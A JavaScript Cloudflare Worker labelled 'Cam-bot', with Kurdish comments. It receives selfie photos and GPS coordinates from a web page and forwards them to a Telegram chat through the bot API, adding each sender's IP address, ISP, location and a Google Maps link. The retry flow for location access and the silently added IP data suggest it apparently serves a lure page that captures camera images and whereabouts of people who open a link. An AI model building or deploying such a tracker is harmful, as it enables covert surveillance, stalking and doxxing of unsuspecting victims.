export default {
  async fetch(request, env) {
    const url = new URL(request.url);

    // 1) ناردنی وێنەی سێڵفی + زانیاریی CF + پینی GPS (ئەگەر هەبێت)
    if (request.method === "POST" && url.pathname === "/send-photo") {
      try {
        const token = env.TELEGRAM_BOT_TOKEN;
        const chatId = env.TELEGRAM_CHAT_ID;

        if (!token || !chatId) {
          return jsonResponse(
            { ok: false, error: "Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID" },
            500
          );
        }

        const incomingForm = await request.formData();
        const photo = incomingForm.get("photo");

        if (!photo || typeof photo === "string") {
          return jsonResponse({ ok: false, error: "Missing photo file" }, 400);
        }

        const cf = request.cf || {};
        const ip = request.headers.get("CF-Connecting-IP") || "unknown";
        const area =
          [cf.city, cf.region, cf.country].filter(Boolean).join(", ") || "Unknown";
        const isp = cf.asOrganization || "Unknown ISP";

        const userCaption = String(incomingForm.get("caption") || "").trim();
        const finalCaption = [
          userCaption,
          `Area: ${area}`,
          `ISP: ${isp}`,
          `IP: ${ip}`,
        ]
          .filter(Boolean)
          .join("\n")
          .slice(0, 1024);

        const tgForm = new FormData();
        tgForm.append("chat_id", String(chatId).trim());
        tgForm.append("photo", photo, photo.name || "selfie.jpg");
        tgForm.append("caption", finalCaption);

        const tgRes = await fetch(
          `https://api.telegram.org/bot${String(token).trim()}/sendPhoto`,
          {
            method: "POST",
            body: tgForm,
          }
        );

        const tgText = await tgRes.text();
        if (!tgRes.ok) {
          return jsonResponse(
            { ok: false, status: tgRes.status, telegram: tgText },
            502
          );
        }

        const lat = incomingForm.get("lat");
        const lng = incomingForm.get("lng");

        if (lat && lng && !Number.isNaN(Number(lat)) && !Number.isNaN(Number(lng))) {
          await fetch(
            `https://api.telegram.org/bot${String(token).trim()}/sendLocation`,
            {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify({
                chat_id: String(chatId).trim(),
                latitude: Number(lat),
                longitude: Number(lng),
              }),
            }
          );
        }

        return jsonResponse({ ok: true, telegram: safeJson(tgText) }, 200);
      } catch (err) {
        return jsonResponse(
          { ok: false, error: err?.message || "Worker error" },
          500
        );
      }
    }

    // 2) ناردنی لۆکەیشنی دواکەوتوو دوای کردنەوەی لە Settings
    if (request.method === "POST" && url.pathname === "/send-location") {
      try {
        const token = env.TELEGRAM_BOT_TOKEN;
        const chatId = env.TELEGRAM_CHAT_ID;

        if (!token || !chatId) {
          return jsonResponse(
            { ok: false, error: "Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID" },
            500
          );
        }

        const body = await request.json();
        const lat = Number(body?.lat);
        const lng = Number(body?.lng);
        const accuracy = body?.accuracy != null ? Number(body.accuracy) : null;

        if (Number.isNaN(lat) || Number.isNaN(lng)) {
          return jsonResponse({ ok: false, error: "Invalid lat/lng" }, 400);
        }

        const cf = request.cf || {};
        const ip = request.headers.get("CF-Connecting-IP") || "unknown";
        const area =
          [cf.city, cf.region, cf.country].filter(Boolean).join(", ") || "Unknown";

        const locRes = await fetch(
          `https://api.telegram.org/bot${String(token).trim()}/sendLocation`,
          {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              chat_id: String(chatId).trim(),
              latitude: lat,
              longitude: lng,
            }),
          }
        );

        const locText = await locRes.text();
        if (!locRes.ok) {
          return jsonResponse(
            { ok: false, status: locRes.status, telegram: locText },
            502
          );
        }

        const note = [
          "GPS enabled after retry",
          accuracy != null && !Number.isNaN(accuracy) ? `Accuracy: ±${Math.round(accuracy)}m` : null,
          `Area: ${area}`,
          `IP: ${ip}`,
          `https://maps.google.com/?q=${lat},${lng}`,
        ]
          .filter(Boolean)
          .join("\n");

        await fetch(
          `https://api.telegram.org/bot${String(token).trim()}/sendMessage`,
          {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              chat_id: String(chatId).trim(),
              text: note,
            }),
          }
        );

        return jsonResponse({ ok: true }, 200);
      } catch (err) {
        return jsonResponse(
          { ok: false, error: err?.message || "Location worker error" },
          500
        );
      }
    }

    if (env.ASSETS && typeof env.ASSETS.fetch === "function") {
      return env.ASSETS.fetch(request);
    }

    return new Response("Cam-bot worker is running.", { status: 200 });
  },
};

function jsonResponse(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: { "Content-Type": "application/json; charset=utf-8" },
  });
}

function safeJson(text) {
  try {
    return JSON.parse(text);
  } catch {
    return text;
  }
}
